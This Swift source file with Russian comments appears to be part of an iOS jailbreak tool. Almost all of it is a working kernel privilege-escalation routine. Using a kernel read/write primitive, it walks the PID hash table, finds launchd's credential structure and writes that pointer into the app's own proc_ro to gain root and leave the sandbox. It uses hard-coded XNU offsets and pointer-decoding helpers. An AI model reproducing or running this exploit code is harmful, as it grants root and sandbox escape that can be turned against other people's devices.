import Foundation
import Darwin

// MARK: - System Manager

/// Управляет реестром компонентов и проверяет реальное состояние ядра.
/// Флаг jailbreakActive здесь не подделывается: ответ берётся из krw_is_ready().
final class SystemManager {
    enum ComponentState {
        case running
        case stopped
        case failed
    }

    private let lock = NSLock()
    private var components: [String: ComponentState] = [:]

    /// Регистрация бэкенда не обязательна: проверка идёт напрямую через krw_is_ready().
    func activateJailbreak(completion: @escaping (Bool) -> Void) {
        // Активация примитива ядра выполняется только через TerminusBackend.verifyKernelAccess.
        // Здесь сообщаем фактическое состояние движка, не выставляя ложный true.
        completion(isJailbreakActive())
    }

    func deactivateJailbreak(completion: @escaping (Bool) -> Void) {
        completion(!isJailbreakActive())
    }

    func isJailbreakActive() -> Bool {
        return RPJKrwIsReady()
    }

    func registerComponent(_ name: String, state: ComponentState) {
        lock.lock()
        components[name] = state
        lock.unlock()
    }

    func getComponentState(_ name: String) -> ComponentState? {
        lock.lock()
        defer { lock.unlock() }
        return components[name]
    }
}

// MARK: - Kernel credential switch (root + выход из sandbox приложения)

/// Временное повышение прав процесса через kernel R/W Terminus.
/// Меняется ровно одно 8-байтовое поле ядра: proc_ro->p_ucred текущего
/// процесса заменяется указателем на ucred процесса-донора (launchd, uid 0),
/// после операции исходное значение возвращается на место.
///
/// Смещения взяты из открытых заголовков XNU (bsd/sys/proc_internal.h,
/// bsd/sys/proc_ro.h, bsd/sys/ucred.h) и совпадают с проверенными на железе
/// константами RemoteCall-демо Terminus (demo_target.m: proc_ro = 0x18,
/// proc_ro->task = 0x8, pid = 0x60, pid_hash_link = 0xa0).
/// Перед записью раскладка проверяется чтением: uid текущего процесса из его
/// ucred должен совпасть с getuid(), а uid донора — быть 0; указатель cr_label
/// обязан указывать в память ядра. После подмены проверяется, что getuid()
/// действительно стал 0, иначе исходный ucred сразу возвращается. Если проверка
/// не прошла, память ядра остаётся без изменений.
enum KernelPrivilegeEscalation {
    private static let procROOffset: UInt64 = 0x18
    private static let procROUcredOffset: UInt64 = 0x28
    private static let procROUcredScanStart: UInt64 = 0x10
    private static let procROUcredScanEnd: UInt64 = 0x40
    private static let procPIDOffset: UInt64 = 0x60
    private static let procPIDHashLinkOffset: UInt64 = 0xA0
    private static let ucredRefOffset: UInt64 = 0x10
    private static let ucredUIDOffset: UInt64 = 0x18
    private static let ucredLabelOffset: UInt64 = 0x78

    struct Session {
        let procRO: UInt64
        let ucredOffset: UInt64
        let originalUcredRaw: UInt64
        let donorUcred: UInt64
        let donorRefOriginal: UInt64
        let donorRefBumped: Bool
        let donorPID: pid_t
        let donorName: String
        let donorUID: UInt32
    }

    private struct UcredMatch {
        let offset: UInt64
        let raw: UInt64
        let decoded: UInt64
    }

    /// Захватывает права донора. При успехе процесс уже работает с ucred
    /// донора — обязательно вызвать release(_:) после операции.
    static func acquire(donorPID: pid_t = 1,
                        donorName: String = "launchd") -> (Session?, String?) {
        guard RPJKrwIsReady() else {
            return (nil, "сессия Terminus не активна")
        }
        let base = RPJKrwKernelBase()
        guard base != 0 else {
            return (nil, "неизвестен адрес ядра")
        }
        // 39-битное ядро: base >> 40 == 0xffffff, иначе 42-битное (как в Terminus demo).
        let bits: UInt32 = (base >> 40) == 0xffffff ? 39 : 42

        let descriptorAddress = RecPlayKernelPIDHashDescriptor()
        guard descriptorAddress != 0 else {
            return (nil, "Terminus не выдал адрес PID-hash descriptor")
        }
        var descriptor: UInt64 = 0
        guard read64(descriptorAddress, &descriptor) else {
            return (nil, "не удалось прочитать PID-hash descriptor")
        }
        let shift = UInt32((descriptor >> 48) & 0x3f)
        guard (32...63).contains(shift) else {
            return (nil, "некорректный сдвиг PID-hash descriptor")
        }
        let mask = UInt64.max >> shift
        guard mask >= 7, mask <= UInt64(UInt32.max), (mask & (mask + 1)) == 0 else {
            return (nil, "некорректная маска PID-hash descriptor")
        }
        let table = pointerForAccess(descriptor, bits: bits)
        guard isKernelPointer(table, bits: bits) else {
            return (nil, "некорректный адрес PID-hash таблицы")
        }

        let ownPID = getpid()
        guard let ownProc = resolveProc(pid: ownPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc текущего процесса (pid \(ownPID))")
        }
        guard let donorProc = resolveProc(pid: donorPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc донора \(donorName) (pid \(donorPID))")
        }
        guard let ownProcRO = readKernelPointer(ownProc + procROOffset, bits: bits),
              let donorProcRO = readKernelPointer(donorProc + procROOffset, bits: bits) else {
            return (nil, "не прочитан proc_ro")
        }
        guard let ownMatch = locateUcred(procRO: ownProcRO, bits: bits,
                                         expectedUID: UInt32(getuid())) else {
            return (nil, "ucred текущего процесса не подтверждён (uid \(getuid()))")
        }
        guard let donorMatch = locateUcred(procRO: donorProcRO, bits: bits,
                                           expectedUID: 0) else {
            return (nil, "ucred донора \(donorName) (uid 0) не подтверждён")
        }

        // Счётчик ссылок донора: +1 на время подмены, чтобы выход процесса не
        // уменьшил чужой cr_ref. Если поле не читается разумно — не трогаем.
        var donorRefOriginal: UInt64 = 0
        var donorRefBumped = false
        if read64(donorMatch.decoded + ucredRefOffset, &donorRefOriginal),
           donorRefOriginal > 0, donorRefOriginal < 1_000_000 {
            var bumped = donorRefOriginal + 1
            donorRefBumped = RPJKrwKwrite(donorMatch.decoded + ucredRefOffset, &bumped,
                                          MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
        }

        var newValue = donorMatch.raw
        guard RPJKrwKwrite(ownProcRO + ownMatch.offset, &newValue,
                           MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue() else {
            if donorRefBumped {
                var restoreRef = donorRefOriginal
                _ = RPJKrwKwrite(donorMatch.decoded + ucredRefOffset, &restoreRef,
                                 MemoryLayout<UInt64>.size)
            }
            return (nil, "kwritebuf(p_ucred) не выполнен: \(RPJKrwLastError())")
        }

        // Подмена должна немедленно отразиться на самом процессе: getuid() —
        // реальный системный вызов по текущему ucred. Если uid не стал 0,
        // раскладка не совпала и указатель возвращается на место.
        guard getuid() == 0, geteuid() == 0 else {
            var original = ownMatch.raw
            _ = RPJKrwKwrite(ownProcRO + ownMatch.offset, &original,
                             MemoryLayout<UInt64>.size)
            if donorRefBumped {
                var restoreRef = donorRefOriginal
                _ = RPJKrwKwrite(donorMatch.decoded + ucredRefOffset, &restoreRef,
                                 MemoryLayout<UInt64>.size)
            }
            return (nil, "p_ucred записан, но uid остался \(getuid()) — раскладка не совпала")
        }

        return (Session(procRO: ownProcRO,
                        ucredOffset: ownMatch.offset,
                        originalUcredRaw: ownMatch.raw,
                        donorUcred: donorMatch.decoded,
                        donorRefOriginal: donorRefOriginal,
                        donorRefBumped: donorRefBumped,
                        donorPID: donorPID,
                        donorName: donorName,
                        donorUID: 0), nil)
    }

    /// Возвращает процессу исходный ucred и выравнивает счётчик ссылок донора.
    @discardableResult
    static func release(_ session: Session) -> Bool {
        var original = session.originalUcredRaw
        let restored = RPJKrwKwrite(session.procRO + session.ucredOffset, &original,
                                    MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
        var refRestored = true
        if session.donorRefBumped {
            var currentRef: UInt64 = 0
            if read64(session.donorUcred + ucredRefOffset, &currentRef) {
                // Ожидаем ровно +1 от нашего инкремента; при расхождении
                // возвращаем исходное значение, чтобы не испортить счётчик.
                var target = session.donorRefOriginal
                if currentRef == session.donorRefOriginal + 1, currentRef > 0 {
                    target = currentRef - 1
                }
                refRestored = RPJKrwKwrite(session.donorUcred + ucredRefOffset, &target,
                                           MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
            } else {
                refRestored = false
            }
        }
        return restored && refRestored
    }

    /// Ищет p_ucred в proc_ro: сначала на документированном смещении 0x28, затем
    /// сканирует 0x10...0x40 (раскладка proc_ro зависит от версии XNU).
    /// Кандидат подтверждается совпадением cr_uid с ожидаемым, указателем
    /// cr_label (+0x78) в память ядра и правдоподобным cr_ref (+0x10).
    private static func locateUcred(procRO: UInt64, bits: UInt32,
                                    expectedUID: UInt32) -> UcredMatch? {
        var offsets: [UInt64] = [procROUcredOffset]
        var scan = procROUcredScanStart
        while scan <= procROUcredScanEnd {
            if scan != procROUcredOffset { offsets.append(scan) }
            scan += 8
        }
        for offset in offsets {
            var raw: UInt64 = 0
            guard read64(procRO + offset, &raw), raw != 0 else { continue }
            var candidates: [UInt64] = []
            let smr = decodeSMRPointer(raw, bits: bits)
            if isKernelPointer(smr, bits: bits) { candidates.append(smr) }
            let access = pointerForAccess(raw, bits: bits)
            if isKernelPointer(access, bits: bits), !candidates.contains(access) {
                candidates.append(access)
            }
            let plain = canonicalize(raw, bits: bits)
            if isKernelPointer(plain, bits: bits), !candidates.contains(plain) {
                candidates.append(plain)
            }
            for decoded in candidates {
                var uid: UInt32 = 0
                guard read32(decoded + ucredUIDOffset, &uid), uid == expectedUID else { continue }
                var rawLabel: UInt64 = 0
                guard read64(decoded + ucredLabelOffset, &rawLabel), rawLabel != 0 else { continue }
                let label = canonicalize(rawLabel, bits: bits)
                guard isKernelPointer(label, bits: bits) else { continue }
                var ref: UInt64 = 0
                guard read64(decoded + ucredRefOffset, &ref),
                      ref > 0, ref < 1_000_000 else { continue }
                return UcredMatch(offset: offset, raw: raw, decoded: decoded)
            }
        }
        return nil
    }

    // MARK: Kernel memory helpers

    private static func read64(_ address: UInt64, _ value: inout UInt64) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
    }

    private static func read32(_ address: UInt64, _ value: inout UInt32) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt32>.size) == RPJKrwStatusOKValue()
    }

    private static func readKernelPointer(_ address: UInt64, bits: UInt32) -> UInt64? {
        var raw: UInt64 = 0
        guard read64(address, &raw) else { return nil }
        let resolved = pointerForAccess(raw, bits: bits)
        return isKernelPointer(resolved, bits: bits) ? resolved : nil
    }

    private static func resolveProc(pid: pid_t, table: UInt64, mask: UInt64,
                                    bits: UInt32) -> UInt64? {
        let index = UInt64(pidHash(UInt32(truncatingIfNeeded: pid))) &
            (mask & UInt64(UInt32.max))
        var rawLink: UInt64 = 0
        guard read64(table + index * UInt64(MemoryLayout<UInt64>.size), &rawLink) else {
            return nil
        }
        for _ in 0..<24 {
            guard rawLink != 0 else { return nil }
            let link = pointerForAccess(rawLink, bits: bits)
            guard isKernelPointer(link, bits: bits), link >= procPIDHashLinkOffset else {
                return nil
            }
            let candidate = link - procPIDHashLinkOffset
            var candidatePID: UInt32 = 0
            guard read32(candidate + procPIDOffset, &candidatePID) else { return nil }
            if candidatePID == UInt32(truncatingIfNeeded: pid) {
                return candidate
            }
            guard read64(link, &rawLink) else { return nil }
        }
        return nil
    }

    /// Хеш pid из XNU (phash): те же константы, что в demo_target.m Terminus.
    private static func pidHash(_ pid: UInt32) -> UInt32 {
        var value = pid
        value ^= value >> 16
        value = value &* 0x7feb352d
        value ^= value >> 15
        value = value &* 0x846ca68b
        value ^= value >> 16
        return value
    }

    private static func canonicalize(_ raw: UInt64, bits: UInt32) -> UInt64 {
        guard bits == 39 || bits == 42 else { return 0 }
        let mask = (UInt64(1) << bits) - 1
        var value = raw & mask
        if value & (UInt64(1) << (bits - 1)) != 0 {
            value |= ~mask
        }
        return value
    }

    private static func pointerForAccess(_ raw: UInt64, bits: UInt32) -> UInt64 {
        let canonical = canonicalize(raw, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return bits == 42
            ? (canonical & ~tagMask) | (raw & tagMask)
            : canonical
    }

    private static func isKernelPointer(_ value: UInt64, bits: UInt32) -> Bool {
        let canonical = canonicalize(value, bits: bits)
        let top = canonical >> 32
        if bits == 39 {
            return canonical != 0 && top >= 0xffffffc0 && top <= 0xfffffff0
        }
        return canonical != 0 && top >= 0xfffffc00 && top <= 0xfffffeff
    }

    /// Декодирует SMR-указатель (proc_ro->p_ucred хранится как SMR_POINTER).
    /// Портировано из demo_target.m Terminus без изменений семантики.
    private static func decodeSMRPointer(_ raw: UInt64, bits: UInt32) -> UInt64 {
        if bits == 39 {
            var value = canonicalize(raw, bits: bits)
            let smrBit: UInt64 = UInt64(2) << 37
            let compact: UInt64 = 0xffffffffffffc000 & ~smrBit
            let pointer: UInt64 = 0xffffffffffffffe0 & ~smrBit
            if (value & smrBit) == 0 {
                if value != 0 { value = (value & compact) | smrBit }
            } else {
                value = (value & pointer) | smrBit
            }
            return canonicalize(value, bits: bits)
        }
        let mask: UInt64 = (UInt64(1) << 42) - 1
        let sign: UInt64 = UInt64(1) << 41
        var value = raw & mask
        if (value & sign) == 0 {
            if value == 0 { return 0 }
            value = (value & ~UInt64(0x3fff) & ~sign) | sign
        } else {
            value &= ~UInt64(0x1f)
        }
        let canonical = canonicalize(value, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return (canonical & ~tagMask) | (raw & tagMask)
    }
}
